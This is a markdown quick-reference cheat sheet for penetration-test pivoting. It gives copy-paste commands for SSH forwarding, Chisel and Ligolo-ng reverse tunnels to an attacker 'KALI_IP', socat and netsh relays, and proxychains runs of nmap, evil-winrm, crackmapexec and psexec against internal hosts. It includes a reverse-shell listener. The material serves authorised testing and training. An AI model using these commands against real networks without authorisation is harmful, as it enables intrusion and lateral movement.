# Pivoting & Port Forwarding Quick Reference

> Copy-paste-ready commands for every pivoting scenario.

---

## SSH Forwarding

```bash
# Local forward: Kali:LOCAL_PORT → INTERNAL:PORT through PIVOT
ssh -L LOCAL_PORT:INTERNAL_IP:PORT user@PIVOT_IP

# Remote forward: expose INTERNAL:PORT back on Kali:LOCAL_PORT
ssh -R LOCAL_PORT:INTERNAL_IP:PORT kali@KALI_IP       # run on pivot

# Dynamic (SOCKS): route anything through pivot
ssh -D 1080 user@PIVOT_IP

# Background + no shell
ssh -f -N -D 1080 user@PIVOT_IP

# With key
ssh -f -N -D 1080 -i id_rsa user@PIVOT_IP
```

---

## Chisel

```bash
# Kali (server)
chisel server --reverse --port 8000

# Pivot → SOCKS proxy on Kali:1080
./chisel client KALI_IP:8000 R:socks

# Pivot → forward specific port (Kali:8080 → INTERNAL:80)
./chisel client KALI_IP:8000 R:8080:INTERNAL_IP:80

# Windows pivot
.\chisel.exe client KALI_IP:8000 R:socks
```

---

## Ligolo-ng

```bash
# Kali setup
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# Pivot (Linux)
./agent -connect KALI_IP:11601 -ignore-cert

# Pivot (Windows)
.\agent.exe -connect KALI_IP:11601 -ignore-cert

# In proxy console → select session → start
# Add route on Kali:
sudo ip route add INTERNAL_SUBNET/24 dev ligolo

# Listener (for reverse shells through pivot)
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

---

## sshuttle

```bash
# Route subnet through SSH pivot (like a VPN)
sshuttle -r user@PIVOT_IP INTERNAL_SUBNET/24

# With key
sshuttle -r user@PIVOT_IP INTERNAL_SUBNET/24 --ssh-cmd "ssh -i id_rsa"
```

---

## socat (on Pivot)

```bash
# Forward single port
socat TCP-LISTEN:8080,fork TCP:INTERNAL_IP:80
socat TCP-LISTEN:4455,fork TCP:INTERNAL_IP:445
```

---

## Windows netsh (on Pivot)

```cmd
:: Forward port
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=INTERNAL_IP

:: List forwards
netsh interface portproxy show all

:: Remove
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

---

## Proxychains

```bash
# Config: /etc/proxychains4.conf
# dynamic_chain
# [ProxyList]
# socks5 127.0.0.1 1080

# Usage
proxychains nmap -sT -Pn INTERNAL_IP -p 21,22,80,443,445,3389
proxychains curl http://INTERNAL_IP
proxychains evil-winrm -i INTERNAL_IP -u admin -p password
proxychains crackmapexec smb INTERNAL_SUBNET/24 -u user -p pass
proxychains impacket-psexec domain/admin@INTERNAL_IP
```

---

## Decision Quick-Pick

| Have SSH? | Need many tools? | → Use |
|-----------|-----------------|-------|
| Yes | Single port | `ssh -L` |
| Yes | Yes (Linux Kali) | `sshuttle` |
| Yes | Yes (any) | `ssh -D` + proxychains |
| No | Yes (seamless) | Ligolo-ng |
| No | Yes (proxy OK) | Chisel |
| No | Single port | socat / netsh |

---

**← Back to [18-pivoting-and-tunneling/README.md](../README.md)**
